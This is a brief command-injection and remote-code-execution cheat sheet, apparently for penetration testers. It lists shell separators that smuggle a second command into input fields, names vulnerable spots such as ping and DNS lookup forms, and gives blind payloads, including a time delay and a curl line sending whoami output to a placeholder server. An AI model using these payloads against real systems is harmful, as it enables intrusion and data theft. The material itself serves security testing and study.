# Command Injection / RCE Reference
Tags: command injection, RCE, remote code execution, OS command, shell, ping

## Injection Characters
- `; id`, `| id`, `` `id` ``, `$(id)`

## Common Spots
- ping/traceroute inputs, DNS lookup fields, file conversion tools

## Blind
- `; sleep 5` (time delay)
- `; curl http://your-server/$(whoami)` (OOB exfiltration)
